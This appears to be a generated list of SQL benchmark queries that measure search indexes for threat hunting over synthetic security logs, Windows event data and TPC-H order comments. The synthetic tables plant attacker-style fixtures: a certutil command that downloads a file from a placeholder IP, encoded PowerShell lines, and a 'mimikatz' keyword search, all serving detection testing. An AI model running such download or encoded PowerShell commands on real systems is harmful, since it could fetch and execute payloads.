# Queries used in the tests

Generated from the code with `uv run make_queries.py`. Catalog and schema names are left out.

## Mixed logs, 200 million rows: data


```sql
SELECT
  id,
  timestamp_micros(unix_micros(TIMESTAMP'2026-11-01 00:00:00') + id * 12960) AS event_time,
  CASE WHEN id BETWEEN 100000100 AND 100000149 THEN 'restricted'
       ELSE element_at(array('firewall','proxy','sshd','windows','edr'), CAST(pmod(id, 5) + 1 AS INT)) END AS log_source,
  CASE
    WHEN pmod(id, 20000000) = 17 THEN concat('action=allow proto=tcp src=', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1), ' dst=203.0.113.7:443 bytes=', pmod(xxhash64(id, 8), 900000))
    WHEN pmod(id, 200000) = 23 THEN concat('action=allow proto=tcp src=', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1), ' dst=203.0.113.7', pmod(id DIV 200000, 10), ':443 bytes=', pmod(xxhash64(id, 8), 900000))
    WHEN id BETWEEN 100000100 AND 100000149 THEN concat('action=allow proto=tcp src=', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1), ' dst=203.0.113.200:8443 bytes=', pmod(xxhash64(id, 8), 900000))
    WHEN pmod(id, 40000000) = 31 THEN concat('{"event":"file_create","host":"', concat('host-', pmod(xxhash64(id, 7), 20000)), '","sha256":"deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef"}')
    WHEN pmod(id, 2000000) = 41 THEN concat('{"event":"process","host":"', concat('host-', pmod(xxhash64(id, 7), 20000)), '","cmd":"',
         CASE WHEN pmod(id DIV 2000000, 2) = 0 THEN 'PowerShell.exe -EncodedCommand' ELSE 'powershell.exe -encodedcommand' END, ' SQBFAFgA"}')
    WHEN pmod(id, 5) = 0 THEN concat('action=', CASE WHEN pmod(xxhash64(id, 9), 3) = 0 THEN 'deny' ELSE 'allow' END, ' proto=tcp src=', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1), ' dst=', concat('198.18.', pmod(xxhash64(id, 4), 256), '.', pmod(xxhash64(id, 5), 254) + 1), ':', pmod(xxhash64(id, 10), 65535) + 1, ' bytes=', pmod(xxhash64(id, 8), 900000))
    WHEN pmod(id, 5) = 1 THEN concat(concat('user', pmod(xxhash64(id, 6), 5000)), ' ', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1), ' GET https://site', pmod(xxhash64(id, 11), 100000), '.example/', sha2(CAST(id AS STRING), 256), ' status=200')
    WHEN pmod(id, 5) = 2 THEN concat('sshd[', pmod(xxhash64(id, 12), 32768), ']: Accepted publickey for ', concat('user', pmod(xxhash64(id, 6), 5000)), ' from ', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1), ' port ', pmod(xxhash64(id, 10), 65535) + 1)
    WHEN pmod(id, 5) = 3 THEN concat('EventID=', element_at(array('4624','4688','4672','4625'), CAST(CASE WHEN pmod(xxhash64(id, 13), 50) = 0 THEN 4 ELSE pmod(xxhash64(id, 14), 3) + 1 END AS INT)), ' Computer=', concat('host-', pmod(xxhash64(id, 7), 20000)), ' Account=', concat('user', pmod(xxhash64(id, 6), 5000)), ' Source=', concat('10.', pmod(xxhash64(id, 1), 256), '.', pmod(xxhash64(id, 2), 256), '.', pmod(xxhash64(id, 3), 254) + 1))
    ELSE concat('{"event":"process","host":"', concat('host-', pmod(xxhash64(id, 7), 20000)), '","user":"', concat('user', pmod(xxhash64(id, 6), 5000)), '","sha256":"', sha2(concat('p', id), 256), '"}')
  END AS message
FROM range(200000000);
```

## Mixed logs: queries (the same ones run on the table without the index)

**ip_substring: Fast, but does it also match .70-.79?**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_substring(message, '203.0.113.7');
```

**ip_word: Is WORD exact for an IP?**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_word(message, '203.0.113.7');
```

**ip_search_ip: Exact, but is search_ip (Beta) accelerated?**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_ip(message, '203.0.113.7');
```

**ip_substring_and_search_ip: Accelerated prefilter plus exact check**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_substring(message, '203.0.113.7') AND search_ip(message, '203.0.113.7');
```

**ip_like: Existing LIKE rules, unchanged**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE message LIKE '%203.0.113.7%';
```

**ip_rlike: Existing regex rules**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE message RLIKE '(^|[^0-9.])203[.]0[.]113[.]7([^0-9.]|$)';
```

**ip_cidr: CIDR hunt**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_ip(message, '203.0.113.0/25');
```

**ip_burst: All hits in one short window**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_word(message, '203.0.113.200');
```

**ip_absent: IOC that is not there (the usual answer)**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_word(message, '203.0.113.251');
```

**ip_last_week: Same IOC, last 7 days only**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE event_time >= timestampadd(DAY, 23, TIMESTAMP'2026-11-01 00:00:00') AND search_word(message, '203.0.113.7');
```

**hash_substring: File hash**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_substring(message, 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef');
```

**cmd_insensitive: Case-insensitive command line**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_substring(message, 'powershell.exe -encodedcommand', case => 'insensitive');
```

**short_substring: 4 characters: below the SUBSTRING minimum**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_substring(message, '4625');
```

**short_word: Same event ID with WORD**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_word(message, '4625');
```

**common_term: Term present in every file**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE search_substring(message, 'action=deny');
```

**ioc_list_50_or: 50 IOCs as constants**
```sql
SELECT count(*) AS hits, max(length(message)) AS max_len FROM so_search WHERE (search_word(message, '203.0.113.7') OR search_word(message, '203.0.113.200') OR search_word(message, '192.0.2.1') OR search_word(message, '192.0.2.2') OR search_word(message, '192.0.2.3') OR search_word(message, '192.0.2.4') OR search_word(message, '192.0.2.5') OR search_word(message, '192.0.2.6') OR search_word(message, '192.0.2.7') OR search_word(message, '192.0.2.8') OR search_word(message, '192.0.2.9') OR search_word(message, '192.0.2.10') OR search_word(message, '192.0.2.11') OR search_word(message, '192.0.2.12') OR search_word(message, '192.0.2.13') OR search_word(message, '192.0.2.14') OR search_word(message, '192.0.2.15') OR search_word(message, '192.0.2.16') OR search_word(message, '192.0.2.17') OR search_word(message, '192.0.2.18') OR search_word(message, '192.0.2.19') OR search_word(message, '192.0.2.20') OR search_word(message, '192.0.2.21') OR search_word(message, '192.0.2.22') OR search_word(message, '192.0.2.23') OR search_word(message, '192.0.2.24') OR search_word(message, '192.0.2.25') OR search_word(message, '192.0.2.26') OR search_word(message, '192.0.2.27') OR search_word(message, '192.0.2.28') OR search_word(message, '192.0.2.29') OR search_word(message, '192.0.2.30') OR search_word(message, '192.0.2.31') OR search_word(message, '192.0.2.32') OR search_word(message, '192.0.2.33') OR search_word(message, '192.0.2.34') OR search_word(message, '192.0.2.35') OR search_word(message, '192.0.2.36') OR search_word(message, '192.0.2.37') OR search_word(message, '192.0.2.38') OR search_word(message, '192.0.2.39') OR search_word(message, '192.0.2.40') OR search_word(message, '192.0.2.41') OR search_word(message, '192.0.2.42') OR search_word(message, '192.0.2.43') OR search_word(message, '192.0.2.44') OR search_word(message, '192.0.2.45') OR search_word(message, '192.0.2.46') OR search_word(message, '192.0.2.47') OR search_word(message, '192.0.2.48'));
```

## LANL Windows events: tables and indexes


```sql
CREATE TABLE so_lanl_base CLUSTER BY (event_time) TBLPROPERTIES (delta.enableRowTracking = true) AS SELECT timestamp_seconds(1483228800 + j.Time) AS event_time, j.EventID AS event_id, j.LogHost AS log_host, j.UserName AS user_name, j.DomainName AS domain_name, j.LogonID AS logon_id, j.LogonType AS logon_type, j.LogonTypeDescription AS logon_type_desc, j.AuthenticationPackage AS auth_package, j.Source AS source_host, j.Destination AS destination_host, j.SubjectUserName AS subject_user_name, j.SubjectDomainName AS subject_domain_name, j.SubjectLogonID AS subject_logon_id, j.ProcessName AS process_name, j.ProcessID AS process_id, j.ParentProcessName AS parent_process_name, j.ParentProcessID AS parent_process_id, j.ServiceName AS service_name, j.Status AS status, j.FailureReason AS failure_reason, value AS message FROM (SELECT value, from_json(value, 'Time BIGINT, EventID INT, LogHost STRING, UserName STRING, DomainName STRING, LogonID STRING, LogonType INT, LogonTypeDescription STRING, AuthenticationPackage STRING, Source STRING, Destination STRING, SubjectUserName STRING, SubjectDomainName STRING, SubjectLogonID STRING, ProcessName STRING, ProcessID STRING, ParentProcessName STRING, ParentProcessID STRING, ServiceName STRING, Status STRING, FailureReason STRING') AS j FROM read_files('/Volumes/<catalog>/<schema>/so_files/lanl', format => 'text'));
```


```sql
OPTIMIZE so_lanl_base;
```


```sql
CREATE TABLE so_lanl_search DEEP CLONE so_lanl_base;
```


```sql
CREATE TABLE so_lanl_fields CLUSTER BY (event_time) TBLPROPERTIES (delta.enableRowTracking = true) AS SELECT * EXCEPT (message) FROM so_lanl_base;
```


```sql
OPTIMIZE so_lanl_fields;
```


```sql
ALTER TABLE so_lanl_search ALTER COLUMN message ENABLE SEARCH OPTIMIZATION SUBSTRING;
```


```sql
ALTER TABLE so_lanl_search ALTER COLUMN message ENABLE SEARCH OPTIMIZATION WORD;
```


```sql
ALTER TABLE so_lanl_fields ALTER COLUMN process_name ENABLE SEARCH OPTIMIZATION WORD;
```

## LANL Windows events: queries

**parsed column, no index**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_lanl_base WHERE process_name = 'Proc005218.exe';
```

**raw log, WORD**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_lanl_search WHERE search_word(message, 'Proc005218.exe');
```

**raw log, SUBSTRING**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_lanl_search WHERE search_substring(message, 'Proc005218.exe');
```

**one field, WORD**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_lanl_fields WHERE search_word(process_name, 'Proc005218.exe');
```

## Command lines: tables and indexes


```sql
CREATE TABLE so_cmd_base CLUSTER BY (event_time) TBLPROPERTIES (delta.enableRowTracking = true) AS SELECT id,
  timestamp_micros(unix_micros(TIMESTAMP'2026-11-01 00:00:00') + id * 12960) AS event_time,
  concat('host-', pmod(xxhash64(id, 21), 20000)) AS host, concat('user', pmod(xxhash64(id, 22), 5000)) AS user_name,
  CASE WHEN pmod(id, 40000000) = 77 THEN 'powershell.exe' WHEN id = 66666666 THEN 'certutil.exe' WHEN pmod(xxhash64(id, 20), 100) < 30 THEN 'svchost.exe'
       WHEN pmod(xxhash64(id, 20), 100) < 50 THEN 'chrome.exe' WHEN pmod(xxhash64(id, 20), 100) < 62 THEN 'powershell.exe' WHEN pmod(xxhash64(id, 20), 100) < 67 THEN 'msiexec.exe'
       WHEN pmod(xxhash64(id, 20), 100) < 80 THEN 'python.exe' WHEN pmod(xxhash64(id, 20), 100) < 90 THEN 'conhost.exe' ELSE 'cmd.exe' END AS process_name,
  CASE WHEN pmod(id, 40000000) = 77 THEN concat('powershell.exe -NoProf -NonInterac -OutPutFormat Text -Encod ', base64(encode(concat('Get-Item ', md5(concat('b', id))), 'UTF-16LE')))
       WHEN id = 66666666 THEN 'certutil.exe -urlcache -f http://203.0.113.9/a.txt a.exe'
       WHEN pmod(xxhash64(id, 20), 100) < 30 THEN concat(r'C:\Windows\System32\svchost.exe -k netsvcs -p -s Svc', pmod(xxhash64(id, 23), 200))
       WHEN pmod(xxhash64(id, 20), 100) < 50 THEN concat(r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --field-trial-handle=',
            pmod(xxhash64(id, 24), 9000), ',i,', pmod(xxhash64(id, 25), 1000000000), ',', pmod(xxhash64(id, 26), 1000000000), ',262144 --lang=en-US --renderer-client-id=', pmod(xxhash64(id, 27), 400), ' /prefetch:1')
       WHEN pmod(xxhash64(id, 20), 100) < 60 THEN concat(r'powershell.exe -NonInteractive -NoProfile -ExecutionPolicy Bypass -File C:\ProgramData\Mgmt\script_',
            pmod(xxhash64(id, 28), 500), '.ps1 -RunId ', regexp_replace(md5(concat('g', id)), '^(.{8})(.{4})(.{4})(.{4})(.{12})$', '$1-$2-$3-$4-$5'))
       WHEN pmod(xxhash64(id, 20), 100) < 62 THEN concat('powershell.exe -NoProfile -EncodedCommand ', base64(encode(concat('Get-Item ', md5(concat('b', id))), 'UTF-16LE')))
       WHEN pmod(xxhash64(id, 20), 100) < 67 THEN concat('msiexec.exe /i {', regexp_replace(md5(concat('g', id)), '^(.{8})(.{4})(.{4})(.{4})(.{12})$', '$1-$2-$3-$4-$5'), '} /qn')
       WHEN pmod(xxhash64(id, 20), 100) < 80 THEN concat(r'python.exe C:\apps\etl_', pmod(xxhash64(id, 29), 300), r'\run.py --batch ', pmod(xxhash64(id, 30), 100000))
       WHEN pmod(xxhash64(id, 20), 100) < 90 THEN r'\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1'
       ELSE concat(r'cmd.exe /c "C:\Users\user', pmod(xxhash64(id, 22), 5000), r'\AppData\Local\Temp\', substr(md5(concat('t', id)), 1, 8), r'\setup.bat"') END AS cmd
FROM range(200000000);
```


```sql
OPTIMIZE so_cmd_base;
```


```sql
CREATE TABLE so_cmd_search DEEP CLONE so_cmd_base;
```


```sql
ALTER TABLE so_cmd_search ALTER COLUMN cmd ENABLE SEARCH OPTIMIZATION SUBSTRING;
```


```sql
ALTER TABLE so_cmd_search ALTER COLUMN cmd ENABLE SEARCH OPTIMIZATION WORD;
```

## Command lines: queries

**attack, word / cmd_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_word(cmd, 'NonInterac');
```

**attack, word / cmd_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_search WHERE search_word(cmd, 'NonInterac');
```

**attack, word / cmd_base + process_name**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_word(cmd, 'NonInterac') AND process_name = 'powershell.exe';
```

**attack, exact text / cmd_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_substring(cmd, '-NoProf -NonInterac -OutPutFormat Text -Encod');
```

**attack, exact text / cmd_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_search WHERE search_substring(cmd, '-NoProf -NonInterac -OutPutFormat Text -Encod');
```

**attack, exact text / cmd_base + process_name**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_substring(cmd, '-NoProf -NonInterac -OutPutFormat Text -Encod') AND process_name = 'powershell.exe';
```

**single download / cmd_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_word(cmd, 'urlcache');
```

**single download / cmd_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_search WHERE search_word(cmd, 'urlcache');
```

**never seen / cmd_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_word(cmd, 'mimikatz');
```

**never seen / cmd_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_search WHERE search_word(cmd, 'mimikatz');
```

**common word / cmd_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_base WHERE search_word(cmd, 'NonInteractive');
```

**common word / cmd_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_cmd_search WHERE search_word(cmd, 'NonInteractive');
```

**naive rule: EncodedCommand / cmd_base**
```sql
SELECT count_if(contains(cmd, '-NoProf -NonInterac -OutPutFormat Text -Encod')) AS hits, count(*) AS alerts FROM so_cmd_base WHERE contains(cmd, '-EncodedCommand');
```

## IP lookup table


```sql
CREATE TABLE so_entities CLUSTER BY (value) AS
      SELECT 'ip' AS entity_type, value, date(event_time) AS event_date, log_source, count(*) AS hits,
             min(event_time) AS first_seen, max(event_time) AS last_seen
      FROM (SELECT event_time, log_source,
                   explode(array_distinct(regexp_extract_all(message, '\\b(\\d{1,3}(?:[.]\\d{1,3}){3})\\b', 1))) AS value
            FROM so_base)
      WHERE value NOT LIKE '10.%' GROUP BY ALL;
```


```sql
OPTIMIZE so_entities;
```

## IP lookup: queries

**scattered IOC / 1. entity lookup**
```sql
SELECT coalesce(sum(hits), 0) AS hits, min(first_seen) AS f, max(last_seen) AS l FROM so_entities WHERE entity_type = 'ip' AND value = '203.0.113.7';
```

**scattered IOC / 2. deep dive, 1 days**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_base WHERE ((event_time >= '2026-11-01' AND event_time < date_add('2026-11-01', 1))) AND search_word(message, '203.0.113.7');
```

**scattered IOC / full search, so_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_base WHERE search_word(message, '203.0.113.7');
```

**scattered IOC / full search, so_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_search WHERE search_word(message, '203.0.113.7');
```

**one-day IOC / 1. entity lookup**
```sql
SELECT coalesce(sum(hits), 0) AS hits, min(first_seen) AS f, max(last_seen) AS l FROM so_entities WHERE entity_type = 'ip' AND value = '203.0.113.200';
```

**one-day IOC / 2. deep dive, 1 days**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_base WHERE ((event_time >= '2026-11-01' AND event_time < date_add('2026-11-01', 1))) AND search_word(message, '203.0.113.200');
```

**one-day IOC / full search, so_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_base WHERE search_word(message, '203.0.113.200');
```

**one-day IOC / full search, so_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_search WHERE search_word(message, '203.0.113.200');
```

**absent IOC / 1. entity lookup**
```sql
SELECT coalesce(sum(hits), 0) AS hits, min(first_seen) AS f, max(last_seen) AS l FROM so_entities WHERE entity_type = 'ip' AND value = '203.0.113.251';
```

**absent IOC / 2. deep dive, 1 days**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_base WHERE ((event_time >= '2026-11-01' AND event_time < date_add('2026-11-01', 1))) AND search_word(message, '203.0.113.251');
```

**absent IOC / full search, so_base**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_base WHERE search_word(message, '203.0.113.251');
```

**absent IOC / full search, so_search**
```sql
SELECT count(*) AS hits, max(event_time) AS last FROM so_search WHERE search_word(message, '203.0.113.251');
```

## Patterns from the documentation, and regex

**UUID, search_word / no index**
```sql
SELECT count(*) AS hits FROM so_cmd_base WHERE search_word(cmd, '<uuid>');
```

**UUID, search_word / index**
```sql
SELECT count(*) AS hits FROM so_cmd_search WHERE search_word(cmd, '<uuid>');
```

**docs: LIKE with two literals / no index**
```sql
SELECT count(*) AS hits FROM so_cmd_base WHERE cmd LIKE '%-OutPutFormat%-Encod%';
```

**docs: LIKE with two literals / index**
```sql
SELECT count(*) AS hits FROM so_cmd_search WHERE cmd LIKE '%-OutPutFormat%-Encod%';
```

**docs: UUID, search_substring / no index**
```sql
SELECT count(*) AS hits FROM so_cmd_base WHERE search_substring(cmd, '<uuid>');
```

**docs: UUID, search_substring / index**
```sql
SELECT count(*) AS hits FROM so_cmd_search WHERE search_substring(cmd, '<uuid>');
```

**docs: two words, search_word / no index**
```sql
SELECT count(*) AS hits FROM so_cmd_base WHERE search_word(cmd, 'NonInterac', 'OutPutFormat');
```

**docs: two words, search_word / index**
```sql
SELECT count(*) AS hits FROM so_cmd_search WHERE search_word(cmd, 'NonInterac', 'OutPutFormat');
```

**regex + search_word / no index**
```sql
SELECT count(*) AS hits FROM so_cmd_base WHERE search_word(cmd, 'NonInterac') AND cmd RLIKE '(?i)-NonInterac(?![a-z])';
```

**regex + search_word / index**
```sql
SELECT count(*) AS hits FROM so_cmd_search WHERE search_word(cmd, 'NonInterac') AND cmd RLIKE '(?i)-NonInterac(?![a-z])';
```

**regex only / no index**
```sql
SELECT count(*) AS hits FROM so_cmd_base WHERE cmd RLIKE '(?i)-NonInterac(?![a-z])';
```

**regex only / index**
```sql
SELECT count(*) AS hits FROM so_cmd_search WHERE cmd RLIKE '(?i)-NonInterac(?![a-z])';
```

**one time window: ILIKE / no index**
```sql
SELECT count(*) AS hits FROM so_base WHERE message ILIKE '%DST=203.0.113.200:8443%';
```

**one time window: ILIKE / index**
```sql
SELECT count(*) AS hits FROM so_search WHERE message ILIKE '%DST=203.0.113.200:8443%';
```

**one time window: LIKE / no index**
```sql
SELECT count(*) AS hits FROM so_base WHERE message LIKE '%dst=203.0.113.200:8443%';
```

**one time window: LIKE / index**
```sql
SELECT count(*) AS hits FROM so_search WHERE message LIKE '%dst=203.0.113.200:8443%';
```

**one time window: search_substring / no index**
```sql
SELECT count(*) AS hits FROM so_base WHERE search_substring(message, 'dst=203.0.113.200:8443');
```

**one time window: search_substring / index**
```sql
SELECT count(*) AS hits FROM so_search WHERE search_substring(message, 'dst=203.0.113.200:8443');
```

**one time window: search_word / no index**
```sql
SELECT count(*) AS hits FROM so_base WHERE search_word(message, '203.0.113.200');
```

**one time window: search_word / index**
```sql
SELECT count(*) AS hits FROM so_search WHERE search_word(message, '203.0.113.200');
```

## Order comments, 1.5 billion rows: table


```sql
CREATE TABLE so_large CLUSTER BY (event_date) TBLPROPERTIES (delta.enableRowTracking = true) AS SELECT o_orderkey AS id, o_orderdate AS event_date, o_comment AS message FROM samples.tpch_sf1000.orders UNION ALL SELECT -1, DATE'1993-02-15', 'powershell.exe -NoProf -NonInterac -OutPutFormat Text -Encod RwBlAHQA' UNION ALL SELECT -2, DATE'1994-03-15', 'powershell.exe -NoProf -NonInterac -OutPutFormat Text -Encod RwBlAHQA' UNION ALL SELECT -3, DATE'1995-04-15', 'powershell.exe -NoProf -NonInterac -OutPutFormat Text -Encod RwBlAHQA' UNION ALL SELECT -4, DATE'1996-05-15', 'powershell.exe -NoProf -NonInterac -OutPutFormat Text -Encod RwBlAHQA' UNION ALL SELECT -5, DATE'1997-06-15', 'powershell.exe -NoProf -NonInterac -OutPutFormat Text -Encod RwBlAHQA' UNION ALL SELECT -10, DATE'1996-05-05', 'request 7d3f0c52-9b1e-4e6a-8f27-5a90c1d4be36 failed' UNION ALL SELECT -100 - id, DATE'1997-03-03', concat('gateway zqtimeout after ', id, ' ms') FROM range(50);
```


```sql
OPTIMIZE so_large;
```

## Order comments: indexes


```sql
ALTER TABLE so_large ALTER COLUMN message ENABLE SEARCH OPTIMIZATION SUBSTRING;
```


```sql
ALTER TABLE so_large ALTER COLUMN message ENABLE SEARCH OPTIMIZATION WORD;
```

## Order comments: queries (the same before and after the index)

**never seen, search_word / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_word(message, 'mimikatz');
```

**attack on 5 days, search_word / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_word(message, 'NonInterac');
```

**attack on 5 days, search_substring / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_substring(message, '-NoProf -NonInterac -OutPutFormat Text -Encod');
```

**one UUID, search_substring / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_substring(message, '7d3f0c52-9b1e-4e6a-8f27-5a90c1d4be36');
```

**one-day incident, LIKE / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE message LIKE '%zqtimeout%';
```

**common word, search_word / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_word(message, 'requests');
```

**regex only / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE message RLIKE '(?i)-NonInterac(\\s|$)';
```

**regex + search_word / before**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_word(message, 'NonInterac') AND message RLIKE '(?i)-NonInterac(\\s|$)';
```

## Order comments: plans sampled on December 30 (RECHECK.md)

**UUID in the data**
```sql
EXPLAIN FORMATTED SELECT count(*) FROM so_large WHERE search_substring(message, '7d3f0c52-9b1e-4e6a-8f27-5a90c1d4be36');
```

**UUID not in the data**
```sql
EXPLAIN FORMATTED SELECT count(*) FROM so_large WHERE search_substring(message, '9f1c2ab7-44d0-4c1e-a7b3-0d5e6f7a8b9c');
```

**LIKE**
```sql
EXPLAIN FORMATTED SELECT count(*) FROM so_large WHERE message LIKE '%zqtimeout%';
```

**WORD control**
```sql
EXPLAIN FORMATTED SELECT count(*) FROM so_large WHERE search_word(message, 'mimikatz');
```

## Order comments: timed searches on December 30 (RECHECK.md, PROFILES.md)

**UUID in the data**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_substring(message, '7d3f0c52-9b1e-4e6a-8f27-5a90c1d4be36');
```

**WORD control**
```sql
SELECT count(*) AS hits, max(event_date) AS last FROM so_large WHERE search_word(message, 'mimikatz');
```

